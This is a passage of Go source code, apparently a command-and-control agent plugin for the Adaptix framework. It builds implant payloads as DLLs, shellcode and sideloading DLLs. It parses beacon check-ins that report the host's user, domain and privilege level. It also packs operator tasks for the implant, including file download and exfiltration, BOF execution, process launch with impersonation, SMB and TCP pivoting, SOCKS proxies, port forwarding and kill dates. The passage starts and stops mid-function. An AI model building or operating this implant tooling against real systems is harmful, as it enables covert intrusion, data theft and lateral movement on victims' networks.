		if generateConfig.Arch == "x86" {
			lFlags += " -Wl,-e,_DllMain@12"
		} else {
			lFlags += " -Wl,-e,DllMain"
		}
		if apiResolution == apiResolutionIATHider {
			postLibs += " -lkernel32"
		}
		if generateConfig.IsSideloading {
			sideloadingContent, err := base64.StdEncoding.DecodeString(generateConfig.SideloadingContent)
			if err != nil {
				return nil, "", errors.New("unknown sideloading DLL format")
			}
			defPath, err := CreateDefinitionFile(sideloadingContent, tempDir)
			if err != nil {
				return nil, "", err
			}
			lFlags += " " + defPath
		}
	} else if generateConfig.Format == "Shellcode" {
		Files += ObjectDir + "/main_shellcode" + Ext
		lFlags += " -shared"
		buildPath = tempDir + "/file.dll"
		Filename += ".bin"
		if generateConfig.Arch == "x86" {
			lFlags += " -Wl,-e,_DllMain@12"
		} else {
			lFlags += " -Wl,-e,DllMain"
		}
	} else {
		_ = os.RemoveAll(tempDir)
		return nil, "", errors.New("unknown file format")
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Output format: %s, Filename: %s", generateConfig.Format, Filename))
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, "Linking payload...")

	var buildArgs []string
	buildArgs = append(buildArgs, strings.Fields(lFlags)...)
	buildArgs = append(buildArgs, strings.Fields(Files)...)
	if postLibs != "" {
		buildArgs = append(buildArgs, strings.Fields(postLibs)...)
	}
	buildArgs = append(buildArgs, "-o", buildPath)

	err = Ts.TsAgentBuildExecute(profile.BuilderId, currentDir, Compiler, buildArgs...)
	if err != nil {
		_ = os.RemoveAll(tempDir)
		return nil, "", err
	}

	buildContent, err := os.ReadFile(buildPath)
	if err != nil {
		return nil, "", err
	}
	_ = os.RemoveAll(tempDir)

	if generateConfig.Format == "Shellcode" {
		stubContent, err := os.ReadFile(stubPath)
		if err != nil {
			return nil, "", err
		}
		Payload = append(stubContent, buildContent...)
	} else {
		Payload = buildContent
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Payload size: %d bytes", len(Payload)))

	/// END CODE HERE

	return Payload, Filename, nil
}

func (p *PluginAgent) CreateAgent(beat []byte) (adaptix.AgentData, adaptix.AgentFunctions, error) {
	var agentData adaptix.AgentData

	/// START CODE HERE

	packer := CreatePacker(beat)

	if false == packer.CheckPacker([]string{"int", "int", "int", "int", "word", "word", "byte", "word", "word", "int", "byte", "byte", "int", "byte", "array", "array", "array", "array", "array"}) {
		return agentData, adaptix.AgentFunctions{}, errors.New("error agentData data")
	}

	agentData.Sleep = packer.ParseInt32()
	agentData.Jitter = packer.ParseInt32()
	agentData.KillDate = int(packer.ParseInt32())
	agentData.WorkingTime = int(packer.ParseInt32())
	agentData.ACP = int(packer.ParseInt16())
	agentData.OemCP = int(packer.ParseInt16())
	agentData.GmtOffset = int(packer.ParseInt8())
	agentData.Pid = fmt.Sprintf("%v", packer.ParseInt16())
	agentData.Tid = fmt.Sprintf("%v", packer.ParseInt16())

	buildNumber := packer.ParseInt32()
	majorVersion := packer.ParseInt8()
	minorVersion := packer.ParseInt8()
	internalIp := packer.ParseInt32()
	flag := packer.ParseInt8()

	agentData.Arch = "x32"
	if (flag & 0b00000001) > 0 {
		agentData.Arch = "x64"
	}

	systemArch := "x32"
	if (flag & 0b00000010) > 0 {
		systemArch = "x64"
	}

	agentData.Elevated = false
	if (flag & 0b00000100) > 0 {
		agentData.Elevated = true
	}

	IsServer := false
	if (flag & 0b00001000) > 0 {
		IsServer = true
	}

	agentData.InternalIP = int32ToIPv4(internalIp)
	agentData.Os, agentData.OsDesc = GetOsVersion(majorVersion, minorVersion, buildNumber, IsServer, systemArch)

	agentData.SessionKey = packer.ParseBytes()
	agentData.Domain = string(packer.ParseBytes())
	agentData.Computer = string(packer.ParseBytes())
	agentData.Username = Ts.TsConvertCpToUTF8(string(packer.ParseBytes()), agentData.ACP)
	agentData.Process = Ts.TsConvertCpToUTF8(string(packer.ParseBytes()), agentData.ACP)

	/// END CODE

	// OpenMalleable always uses the RSA-delivered AES session key for framework task traffic.
	transport := transportFromCryptoMarker(string(packer.buffer))
	agentData.CustomData = []byte(transport)
	ext := &ExtenderAgent{Transport: transport}
	return agentData, makeAgentFunctions(ext), nil
}

// Extender methods

func (ext *ExtenderAgent) stageSessionKey(agentId int64, sessionKey []byte) {
	if ext == nil || agentId == 0 || len(sessionKey) != 16 {
		return
	}
	keyCopy := make([]byte, len(sessionKey))
	copy(keyCopy, sessionKey)

	ext.pendingKeyMu.Lock()
	defer ext.pendingKeyMu.Unlock()
	ext.pendingAgentId = agentId
	ext.pendingSessionKey = keyCopy
}

func (ext *ExtenderAgent) pendingKey() (int64, []byte, bool) {
	if ext == nil {
		return 0, nil, false
	}
	ext.pendingKeyMu.Lock()
	defer ext.pendingKeyMu.Unlock()
	if ext.pendingAgentId == 0 || len(ext.pendingSessionKey) != 16 {
		return 0, nil, false
	}
	keyCopy := make([]byte, len(ext.pendingSessionKey))
	copy(keyCopy, ext.pendingSessionKey)
	return ext.pendingAgentId, keyCopy, true
}

func (ext *ExtenderAgent) commitPendingSessionKey() {
	agentId, sessionKey, ok := ext.pendingKey()
	if !ok {
		return
	}
	err := Ts.TsAgentUpdateDataPartial(agentId, struct {
		SessionKey *[]byte `json:"a_session_key"`
	}{SessionKey: &sessionKey})
	if err != nil {
		return
	}

	ext.pendingKeyMu.Lock()
	defer ext.pendingKeyMu.Unlock()
	if ext.pendingAgentId == agentId && len(ext.pendingSessionKey) == len(sessionKey) && string(ext.pendingSessionKey) == string(sessionKey) {
		for i := range ext.pendingSessionKey {
			ext.pendingSessionKey[i] = 0
		}
		ext.pendingAgentId = 0
		ext.pendingSessionKey = nil
	}
}

func (ext *ExtenderAgent) Encrypt(data []byte, key []byte) ([]byte, error) {
	/// START CODE
	encrypted, err := AESCBCEncrypt(data, key)
	if err != nil {
		return nil, err
	}
	if len(data) > 0 {
		ext.commitPendingSessionKey()
	}
	return encrypted, nil
	/// END CODE
}

func (ext *ExtenderAgent) Decrypt(data []byte, key []byte) ([]byte, error) {
	/// START CODE
	decrypted, err := AESCBCDecrypt(data, key)
	if err == nil {
		return decrypted, nil
	}
	_, pendingSessionKey, ok := ext.pendingKey()
	if ok {
		decrypted, pendingErr := AESCBCDecrypt(data, pendingSessionKey)
		if pendingErr == nil {
			ext.commitPendingSessionKey()
			return decrypted, nil
		}
	}
	return nil, err
	/// END CODE
}

func PackTasks(agentData adaptix.AgentData, tasks []adaptix.TaskData) ([]byte, error) {

	var packData []byte

	/// START CODE HERE

	var (
		array []interface{}
		err   error
	)

	for _, taskData := range tasks {
		array = append(array, taskData.Data)
		array = append(array, int(taskData.TaskId))
	}

	packData, err = PackArray(array)
	if err != nil {
		return nil, err
	}

	size := make([]byte, 4)
	binary.LittleEndian.PutUint32(size, uint32(len(packData)))
	packData = append(size, packData...)

	/// END CODE

	return packData, nil
}

func PivotPackData(pivotId string, data []byte) (adaptix.TaskData, error) {
	var (
		packData []byte
		err      error = nil
	)

	/// START CODE HERE

	id, _ := strconv.ParseInt(pivotId, 16, 64)
	array := []interface{}{COMMAND_PIVOT_EXEC, int(id), len(data), data}
	packData, _ = PackArray(array)

	/// END CODE

	taskData := adaptix.TaskData{
		TaskId: int64(rand.Uint32()),
		Type:   adaptix.TASK_TYPE_PROXY_DATA,
		Data:   packData,
		Sync:   false,
	}

	return taskData, err
}

func (ext *ExtenderAgent) CreateCommand(agentData adaptix.AgentData, args map[string]any) (adaptix.TaskData, adaptix.ConsoleMessageData, error) {
	var (
		taskData    adaptix.TaskData
		messageData adaptix.ConsoleMessageData
		err         error
	)

	command, ok := args["command"].(string)
	if !ok {
		return taskData, messageData, errors.New("'command' must be set")
	}
	subcommand, _ := args["subcommand"].(string)

	taskData = adaptix.TaskData{
		Type: adaptix.TASK_TYPE_TASK,
		Sync: true,
	}

	messageData = adaptix.ConsoleMessageData{
		Status: adaptix.MESSAGE_INFO,
		Text:   "",
	}
	messageData.Message, _ = args["message"].(string)

	/// START CODE HERE

	var array []interface{}

	switch command {

	case "cat":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_CAT, Ts.TsConvertUTF8toCp(path, agentData.ACP)}

	case "cd":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}

		array = []interface{}{COMMAND_CD, Ts.TsConvertUTF8toCp(path, agentData.ACP)}

	case "cp":
		var src string
		var dst string
		src, err = adaptix.GetStringArg(args, "src")
		if err != nil {
			goto RET
		}
		dst, err = adaptix.GetStringArg(args, "dst")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_COPY, Ts.TsConvertUTF8toCp(src, agentData.ACP), Ts.TsConvertUTF8toCp(dst, agentData.ACP)}

	case "disks":
		array = []interface{}{COMMAND_DISKS}

	case "download":
		var path string
		path, err = adaptix.GetStringArg(args, "file")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_DOWNLOAD, Ts.TsConvertUTF8toCp(path, agentData.ACP)}

	case "execute":
		if subcommand == "bof" {
			var bofFile string
			var bofContent []byte
			var params []byte

			taskData.Type = adaptix.TASK_TYPE_JOB

			async := adaptix.GetBoolArg(args, "-a")
			bofFile, err = adaptix.GetStringArg(args, "bof")
			if err != nil {
				goto RET
			}
			bofContent, err := base64.StdEncoding.DecodeString(bofFile)
			if err != nil {
				goto RET
			}

			paramData, ok := args["param_data"].(string)
			if ok {
				params, err = base64.StdEncoding.DecodeString(paramData)
				if err != nil {
					params = []byte(paramData)
					params = append(params, 0)
				}
			}

			array = []interface{}{COMMAND_EXEC_BOF, async, "go", len(bofContent), bofContent, len(params), params}
		} else {
			err = errors.New("subcommand must be 'bof'")
			goto RET
		}

	case "exfil":
		var fid string
		var fileId int64

		fid, err = adaptix.GetStringArg(args, "file_id")
		if err != nil {
			goto RET
		}
		fileId, err = strconv.ParseInt(fid, 16, 64)
		if err != nil {
			goto RET
		}

		if subcommand == "cancel" {
			array = []interface{}{COMMAND_EXFIL, adaptix.TRANSFER_STATE_CANCELED, int(fileId)}
		} else if subcommand == "stop" {
			array = []interface{}{COMMAND_EXFIL, adaptix.TRANSFER_STATE_STOPPED, int(fileId)}
		} else if subcommand == "start" {
			array = []interface{}{COMMAND_EXFIL, adaptix.TRANSFER_STATE_RUNNING, int(fileId)}
		} else {
			err = errors.New("subcommand must be 'cancel', 'start' or 'stop'")
			goto RET
		}

	case "getuid":
		array = []interface{}{COMMAND_GETUID}

	case "helloworld":
		array = []interface{}{COMMAND_HELLOWORLD}

	case "beacon-interpreter":
		var sourceFile string
		var sourceContent []byte
		var scriptArgs []string

		taskData.Type = adaptix.TASK_TYPE_JOB

		sourceFile, err = adaptix.GetStringArg(args, "source")
		if err != nil {
			goto RET
		}
		sourceContent, err = base64.StdEncoding.DecodeString(sourceFile)
		if err != nil {
			goto RET
		}
		if len(sourceContent) == 0 {
			err = errors.New("source file must not be empty")
			goto RET
		}

		scriptArgsRaw, _ := args["args"].(string)
		scriptArgs, err = splitInterpreterArgs(scriptArgsRaw)
		if err != nil {
			goto RET
		}

		array = []interface{}{COMMAND_BEACON_INTERPRETER, len(sourceContent), sourceContent, len(scriptArgs)}
		for _, scriptArg := range scriptArgs {
			array = append(array, Ts.TsConvertUTF8toCp(scriptArg, agentData.ACP))
		}

	case "rotatekey":
		array = []interface{}{COMMAND_ROTATEKEY}

	case "udc2":
		if subcommand == "list" {
			array = []interface{}{COMMAND_UDC2_BOFS, 1}

		} else if subcommand == "add" {
			var bofFile string
			var bofContent []byte
			var bofName string
			var bofPath string
			var indexFloat float64

			bofFile, err = adaptix.GetStringArg(args, "bof")
			if err != nil {
				goto RET
			}
			bofContent, err = base64.StdEncoding.DecodeString(bofFile)
			if err != nil {
				goto RET
			}
			if err = validateUDC2BOF(bofContent, agentData.Arch); err != nil {
				goto RET
			}
			bofName, _ = args["name"].(string)
			bofName = strings.TrimSpace(bofName)
			if bofName == "" {
				bofPath, err = adaptix.GetStringArg(args, "bof_path")
				if err != nil {
					goto RET
				}
				bofName = filepath.Base(filepath.Clean(bofPath))
			}

			indexFloat, err = adaptix.GetFloatArg(args, "index")
			if err != nil {
				goto RET
			}
			index := int(indexFloat)
			if index < 1 || float64(index) != indexFloat {
				err = errors.New("index must be a positive integer")
				goto RET
			}

			array = []interface{}{COMMAND_UDC2_BOFS, 2, index - 1, bofName, len(bofContent), bofContent}

		} else if subcommand == "remove" {
			var indexFloat float64
			indexFloat, err = adaptix.GetFloatArg(args, "index")
			if err != nil {
				goto RET
			}
			index := int(indexFloat)
			if index < 1 || float64(index) != indexFloat {
				err = errors.New("index must be a positive integer")
				goto RET
			}

			array = []interface{}{COMMAND_UDC2_BOFS, 3, index - 1}

		} else if subcommand == "mode" {
			var modeFloat float64
			modeFloat, err = adaptix.GetFloatArg(args, "mode")
			if err != nil {
				goto RET
			}
			mode := int(modeFloat)
			if (mode != 1 && mode != 2 && mode != 3) || float64(mode) != modeFloat {
				err = errors.New("mode must be 1 (round_robin), 2 (fallback) or 3 (random)")
				goto RET
			}

			array = []interface{}{COMMAND_UDC2_BOFS, 4, mode - 1}

		} else if subcommand == "switch" {
			var indexFloat float64
			indexFloat, err = adaptix.GetFloatArg(args, "index")
			if err != nil {
				goto RET
			}
			index := int(indexFloat)
			if index < 1 || float64(index) != indexFloat {
				err = errors.New("index must be a positive integer")
				goto RET
			}

			array = []interface{}{COMMAND_UDC2_BOFS, 5, index - 1}

		} else {
			err = errors.New("subcommand must be 'list', 'add', 'remove', 'mode' or 'switch'")
			goto RET
		}

	case "beacon_config":
		if subcommand == "list" {
			array = []interface{}{COMMAND_BC_HOSTS, 1}

		} else if subcommand == "add" {
			var hostArg string
			hostArg, err = adaptix.GetStringArg(args, "address")
			if err != nil {
				goto RET
			}
			hostArg = strings.TrimSpace(hostArg)
			if hostArg == "" {
				err = errors.New("address must not be empty")
				goto RET
			}

			host := hostArg
			port := 0
			if ext.Transport == "OpenMalleableDNS" {
				if strings.Contains(hostArg, ":") {
					host, portStr, splitErr := net.SplitHostPort(hostArg)
					if splitErr != nil {
						err = fmt.Errorf("invalid address format, use hostname or host:port (e.g. www.example.com): %v", splitErr)
						goto RET
					}
					host = strings.TrimSpace(host)
					port, convErr := strconv.Atoi(portStr)
					if convErr != nil || port < 1 || port > 65535 {
						err = errors.New("port must be from 1 to 65535")
						goto RET
					}
				}
			} else {
				host, portStr, splitErr := net.SplitHostPort(hostArg)
				if splitErr != nil {
					err = fmt.Errorf("invalid address format, use host:port (e.g. www.example.com:1234): %v", splitErr)
					goto RET
				}
				host = strings.TrimSpace(host)
				port, convErr := strconv.Atoi(portStr)
				if convErr != nil || port < 1 || port > 65535 {
					err = errors.New("port must be from 1 to 65535")
					goto RET
				}
			}
			if host == "" {
				err = errors.New("host must not be empty")
				goto RET
			}

			index := int(0xFFFFFFFF)
			if indexRaw, ok := args["index"]; ok && indexRaw != nil {
				indexFloat, ok := indexRaw.(float64)
				if !ok {
					err = errors.New("index must be a positive integer")
					goto RET
				}
				index = int(indexFloat)
				if index < 1 || float64(index) != indexFloat {
					err = errors.New("index must be a positive integer")
					goto RET
				}
				index--
			}

			array = []interface{}{COMMAND_BC_HOSTS, 2, index, host, port}

		} else if subcommand == "remove" {
			var indexFloat float64
			indexFloat, err = adaptix.GetFloatArg(args, "index")
			if err != nil {
				goto RET
			}
			index := int(indexFloat)
			if index < 1 || float64(index) != indexFloat {
				err = errors.New("index must be a positive integer")
				goto RET
			}

			array = []interface{}{COMMAND_BC_HOSTS, 3, index - 1}

		} else if subcommand == "mode" {
			var modeFloat float64
			modeFloat, err = adaptix.GetFloatArg(args, "mode")
			if err != nil {
				goto RET
			}
			mode := int(modeFloat)
			if (mode != 1 && mode != 2 && mode != 3) || float64(mode) != modeFloat {
				err = errors.New("mode must be 1 (round_robin), 2 (fallback) or 3 (random)")
				goto RET
			}

			array = []interface{}{COMMAND_BC_HOSTS, 4, mode - 1}

		} else if subcommand == "switch" {
			var indexFloat float64
			indexFloat, err = adaptix.GetFloatArg(args, "index")
			if err != nil {
				goto RET
			}
			index := int(indexFloat)
			if index < 1 || float64(index) != indexFloat {
				err = errors.New("index must be a positive integer")
				goto RET
			}

			array = []interface{}{COMMAND_BC_HOSTS, 5, index - 1}

		} else {
			err = errors.New("subcommand must be 'list', 'add', 'remove', 'mode' or 'switch'")
			goto RET
		}

	case "jobs":
		if subcommand == "list" {
			array = []interface{}{COMMAND_JOB_LIST}

		} else if subcommand == "kill" {
			var job string
			var jobId int64

			job, err = adaptix.GetStringArg(args, "task_id")
			if err != nil {
				goto RET
			}
			jobId, err = strconv.ParseInt(job, 16, 64)
			if err != nil {
				goto RET
			}

			array = []interface{}{COMMAND_JOBS_KILL, int(jobId)}
		} else {
			err = errors.New("subcommand must be 'list' or 'kill'")
			goto RET
		}

	case "link":
		if subcommand == "smb" {
			var target string
			var pipename string
			target, err = adaptix.GetStringArg(args, "target")
			if err != nil {
				goto RET
			}
			pipename, err = adaptix.GetStringArg(args, "pipename")
			if err != nil {
				goto RET
			}
			pipe := fmt.Sprintf("\\\\%s\\pipe\\%s", target, pipename)

			array = []interface{}{COMMAND_LINK, 1, pipe}

		} else if subcommand == "tcp" {
			var target string
			var port float64
			target, err = adaptix.GetStringArg(args, "target")
			if err != nil {
				goto RET
			}
			port, err = adaptix.GetFloatArg(args, "port")
			if err != nil {
				goto RET
			}
			array = []interface{}{COMMAND_LINK, 2, target, int(port)}

		} else {
			err = errors.New("subcommand must be 'smb' or 'tcp'")
			goto RET
		}

	case "ls":
		var dir string
		dir, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_LS, Ts.TsConvertUTF8toCp(dir, agentData.ACP)}

	case "lportfwd":
		taskData.Type = adaptix.TASK_TYPE_TUNNEL

		lportNumber, _ := adaptix.GetFloatArg(args, "lport")
		lport := int(lportNumber)
		if lport < 1 || lport > 65535 {
			err = errors.New("port must be from 1 to 65535")
			goto RET
		}

		if subcommand == "start" {
			var lhost string
			var fhost string
			var tunnelId int64
			lhost, err = adaptix.GetStringArg(args, "lhost")
			if err != nil {
				goto RET
			}
			fhost, err = adaptix.GetStringArg(args, "fwdhost")
			if err != nil {
				goto RET
			}
			fportNumber, _ := adaptix.GetFloatArg(args, "fwdport")
			fport := int(fportNumber)
			if fport < 1 || fport > 65535 {
				err = errors.New("port must be from 1 to 65535")
				goto RET
			}

			tunnelId, err = Ts.TsTunnelCreateLportfwd(agentData.Id, "", lhost, lport, fhost, fport)
			if err != nil {
				goto RET
			}
			taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
			if err != nil {
				goto RET
			}

			taskData.Message = fmt.Sprintf("Started local port forwarding on %s:%d to %s:%d", lhost, lport, fhost, fport)
			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.ClearText = "\n"

		} else if subcommand == "stop" {
			taskData.Completed = true

			Ts.TsTunnelStopLportfwd(agentData.Id, lport)

			taskData.Message = fmt.Sprintf("Local port forwarding on %d stopped", lport)
			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.ClearText = "\n"

		} else {
			err = errors.New("subcommand must be 'start' or 'stop'")
			goto RET
		}

	case "mv":
		var src string
		var dst string
		src, err = adaptix.GetStringArg(args, "src")
		if err != nil {
			goto RET
		}
		dst, err = adaptix.GetStringArg(args, "dst")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_MV, Ts.TsConvertUTF8toCp(src, agentData.ACP), Ts.TsConvertUTF8toCp(dst, agentData.ACP)}

	case "mkdir":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_MKDIR, Ts.TsConvertUTF8toCp(path, agentData.ACP)}

	case "profile":
		if subcommand == "download.chunksize" {
			var size float64
			size, err = adaptix.GetFloatArg(args, "size")
			if err != nil {
				goto RET
			}
			array = []interface{}{COMMAND_PROFILE, 2, int(size)}

		} else if subcommand == "killdate" {
			var dt string
			dt, err = adaptix.GetStringArg(args, "datetime")
			if err != nil {
				goto RET
			}

			killDate := 0
			if dt != "0" {
				var t time.Time
				t, err = time.Parse("02.01.2006 15:04:05", dt)
				if err != nil {
					err = errors.New("Invalid date format, use: 'DD.MM.YYYY hh:mm:ss'")
					goto RET
				}
				killDate = int(t.Unix())
			}
			array = []interface{}{COMMAND_PROFILE, 3, killDate}

		} else if subcommand == "workingtime" {
			var t string
			t, err = adaptix.GetStringArg(args, "time")
			if err != nil {
				goto RET
			}

			workingTime := 0
			if t != "0" {
				workingTime, err = parseStringToWorkingTime(t)
				if err != nil {
					goto RET
				}
			}
			array = []interface{}{COMMAND_PROFILE, 4, workingTime}

		} else {
			err = errors.New("subcommand for 'profile' not found")
			goto RET
		}

	case "ps":
		if subcommand == "list" {
			array = []interface{}{COMMAND_PS_LIST}

		} else if subcommand == "kill" {
			var pid float64
			pid, err = adaptix.GetFloatArg(args, "pid")
			if err != nil {
				goto RET
			}
			array = []interface{}{COMMAND_PS_KILL, int(pid)}

		} else if subcommand == "run" {
			taskData.Type = adaptix.TASK_TYPE_JOB

			output := adaptix.GetBoolArg(args, "-o")
			impersonation := adaptix.GetBoolArg(args, "-i")
			suspend := adaptix.GetBoolArg(args, "-s")
			programState := 0
			if suspend {
				programState = 4
			}
			programArgs, _ := args["args"].(string)
			programArgs = Ts.TsConvertUTF8toCp(programArgs, agentData.ACP)

			array = []interface{}{COMMAND_PS_RUN, output, impersonation, programState, programArgs}

		} else {
			err = errors.New("subcommand must be 'list', 'kill' or 'run'")
			goto RET
		}

	case "pwd":
		array = []interface{}{COMMAND_PWD}

	case "rev2self":
		array = []interface{}{COMMAND_REV2SELF}

	case "rm":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_RM, Ts.TsConvertUTF8toCp(path, agentData.ACP)}

	case "rportfwd":
		taskData.Type = adaptix.TASK_TYPE_TUNNEL

		lportNumber, _ := adaptix.GetFloatArg(args, "lport")
		lport := int(lportNumber)
		if lport < 1 || lport > 65535 {
			err = errors.New("port must be from 1 to 65535")
			goto RET
		}

		if subcommand == "start" {
			var fhost string
			fhost, err = adaptix.GetStringArg(args, "fwdhost")
			if err != nil {
				goto RET
			}
			fportNumber, _ := adaptix.GetFloatArg(args, "fwdport")
			fport := int(fportNumber)
			if fport < 1 || fport > 65535 {
				err = errors.New("port must be from 1 to 65535")
				goto RET
			}

			var tunnelId int64
			tunnelId, err = Ts.TsTunnelCreateRportfwd(agentData.Id, "", lport, fhost, fport)
			if err != nil {
				goto RET
			}
			taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
			if err != nil {
				goto RET
			}

			messageData.Message = fmt.Sprintf("Starting reverse port forwarding %d to %s:%d", lport, fhost, fport)
			messageData.Status = adaptix.MESSAGE_INFO

		} else if subcommand == "stop" {
			taskData.Completed = true

			Ts.TsTunnelStopRportfwd(agentData.Id, lport)

			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.Message = "Reverse port forwarding has been stopped"

		} else {
			err = errors.New("subcommand must be 'start' or 'stop'")
			goto RET
		}

	case "sleep":
		var sleepTime int
		var sleepInt int
		sleep, err := adaptix.GetStringArg(args, "sleep")
		if err != nil {
			goto RET
		}
		jitter, _ := adaptix.GetFloatArg(args, "jitter")
		jitterTime := int(jitter)

		sleepInt, err = strconv.Atoi(sleep)
		if err == nil {
			sleepTime = sleepInt
		} else {
			var t time.Duration
			t, err = time.ParseDuration(sleep)
			if err == nil {
				sleepTime = int(t.Seconds())
			} else {
				err = errors.New("sleep must be in '%h%m%s' format or number of seconds")
				goto RET
			}
		}
		if jitterTime < 0 || jitterTime > 100 {
			err = errors.New("jitter must be from 0 to 100")
			goto RET
		}
		if jitterTime > 0 {
			messageData.Message = fmt.Sprintf("Task: sleep to %v with %v%% jitter", sleep, jitterTime)
		} else {
			messageData.Message = fmt.Sprintf("Task: sleep to %v", sleep)
		}

		array = []interface{}{COMMAND_PROFILE, 1, sleepTime, jitterTime}

	case "burst":
		if subcommand == "show" {
			array = []interface{}{COMMAND_PROFILE, 6}
			messageData.Message = "Task: show burst config"

		} else if subcommand == "set" {
			var enabled float64
			var sleepVal float64
			var jitterVal float64
			enabled, err = adaptix.GetFloatArg(args, "enabled")
			if err != nil {
				err = errors.New("parameter 'enabled' must be set (1=on, 0=off)")
				goto RET
			}
			burstEnabled := int(enabled)
			if burstEnabled != 0 && burstEnabled != 1 {
				err = errors.New("parameter 'enabled' must be 0 or 1")
				goto RET
			}

			burstSleep := 50
			sleepVal, err = adaptix.GetFloatArg(args, "sleep")
			if err == nil {
				burstSleep = int(sleepVal)
				if burstSleep < 0 || burstSleep > 10000 {
					err = errors.New("burst sleep must be from 0 to 10000 ms")
					goto RET
				}
			}

			burstJitter := 0
			jitterVal, err = adaptix.GetFloatArg(args, "jitter")
			if err == nil {
				burstJitter = int(jitterVal)
				if burstJitter < 0 || burstJitter > 90 {
					err = errors.New("burst jitter must be from 0 to 90%%")
					goto RET
				}
			}

			messageData.Message = fmt.Sprintf("Task: set burst config - %s", formatBurstStatus(burstEnabled, burstSleep, burstJitter))
			array = []interface{}{COMMAND_PROFILE, 5, burstEnabled, burstSleep, burstJitter}

		} else {
			err = errors.New("subcommand for 'burst' must be 'show' or 'set'")
			goto RET
		}

	case "socks":
		var portNumber float64

		taskData.Type = adaptix.TASK_TYPE_TUNNEL

		portNumber, err = adaptix.GetFloatArg(args, "port")
		port := int(portNumber)
		if port < 1 || port > 65535 || err != nil {
			err = errors.New("port must be from 1 to 65535")
			goto RET
		}

		if subcommand == "start" {
			var address string
			var tunnelId int64
			address, err = adaptix.GetStringArg(args, "address")
			if err != nil {
				goto RET
			}

			version4 := adaptix.GetBoolArg(args, "-socks4")
			if version4 {
				tunnelId, err = Ts.TsTunnelCreateSocks4(agentData.Id, "", address, port)
				if err != nil {
					goto RET
				}
				taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
				if err != nil {
					goto RET
				}
				taskData.Message = fmt.Sprintf("Socks4 server running on port %d", port)

			} else {
				auth := adaptix.GetBoolArg(args, "-auth")
				if auth {
					var username string
					var password string
					username, err = adaptix.GetStringArg(args, "username")
					if err != nil {
						goto RET
					}
					password, err = adaptix.GetStringArg(args, "password")
					if err != nil {
						goto RET
					}
					tunnelId, err = Ts.TsTunnelCreateSocks5(agentData.Id, "", address, port, true, username, password)
					if err != nil {
						goto RET
					}
					taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
					if err != nil {
						goto RET
					}

					taskData.Message = fmt.Sprintf("Socks5 (with Auth) server running on port %d", port)

				} else {
					tunnelId, err = Ts.TsTunnelCreateSocks5(agentData.Id, "", address, port, false, "", "")
					if err != nil {
						goto RET
					}
					taskData.TaskId, err = Ts.TsTunnelStart(tunnelId)
					if err != nil {
						goto RET
					}

					taskData.Message = fmt.Sprintf("Socks5 server running on port %d", port)
				}
			}
			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.ClearText = "\n"

		} else if subcommand == "stop" {
			taskData.Completed = true

			Ts.TsTunnelStopSocks(agentData.Id, port)

			taskData.MessageType = adaptix.MESSAGE_SUCCESS
			taskData.Message = "Socks5 server has been stopped"
			taskData.ClearText = "\n"

		} else {
			err = errors.New("subcommand must be 'start' or 'stop'")
			goto RET
		}

	case "terminate", "exit":
		if command == "exit" || subcommand == "" || subcommand == "process" {
			array = []interface{}{COMMAND_TERMINATE, 2}
		} else if subcommand == "thread" {
			array = []interface{}{COMMAND_TERMINATE, 1}
		} else {
			err = errors.New("subcommand must be 'thread' or 'process'")
			goto RET
		}

	case "unlink":
		var pivotName string
		pivotName, err = adaptix.GetStringArg(args, "id")
		if err != nil {
			goto RET
		}

		pivotId, _, _ := Ts.TsGetPivotInfoByName(pivotName)
		if pivotId == "" {
			err = fmt.Errorf("pivot %s does not exist", pivotName)
			goto RET
		}
		id, _ := strconv.ParseInt(pivotId, 16, 64)

		array = []interface{}{COMMAND_UNLINK, int(id)}

	case "upload":
		var fileName string
		var localFile string
		var fileContent []byte

		fileName, err = adaptix.GetStringArg(args, "remote_path")
		if err != nil {
			goto RET
		}
		localFile, err = adaptix.GetStringArg(args, "local_file")
		if err != nil {
			goto RET
		}
		fileContent, err = base64.StdEncoding.DecodeString(localFile)
		if err != nil {
			goto RET
		}

		memoryId := CreateTaskCommandSaveMemory(Ts, agentData.Id, fileContent)

		array = []interface{}{COMMAND_UPLOAD, memoryId, Ts.TsConvertUTF8toCp(fileName, agentData.ACP)}

	default:
		err = errors.New(fmt.Sprintf("Command '%v' not found", command))
		goto RET
	}

	taskData.Data, err = PackArray(array)

	/// END CODE

RET:
	return taskData, messageData, err
}

func (ext *ExtenderAgent) ProcessData(agentData adaptix.AgentData, decryptedData []byte) error {
	var outTasks []adaptix.TaskData

	taskData := adaptix.TaskData{
		Type:        adaptix.TASK_TYPE_TASK,
		AgentId:     agentData.Id,
		FinishDate:  time.Now().Unix(),
		MessageType: adaptix.MESSAGE_SUCCESS,
		Completed:   true,
		Sync:        true,
	}

	/// START CODE

	decompressed := decryptedData
	if ext.Transport == "OpenMalleableDNS" {
		var ok bool
		decompressed, ok = decompressZlibData(decryptedData)
		if !ok {
			return errors.New("invalid OpenMalleableDNS response frame")
		}
	} else if ext.Transport == "" {
		// Agents restored from versions that predate transport persistence may be DNS sessions.
		if legacyPayload, ok := decompressZlibData(decryptedData); ok {
			decompressed = legacyPayload
		}
	}

	packer := CreatePacker(decompressed)

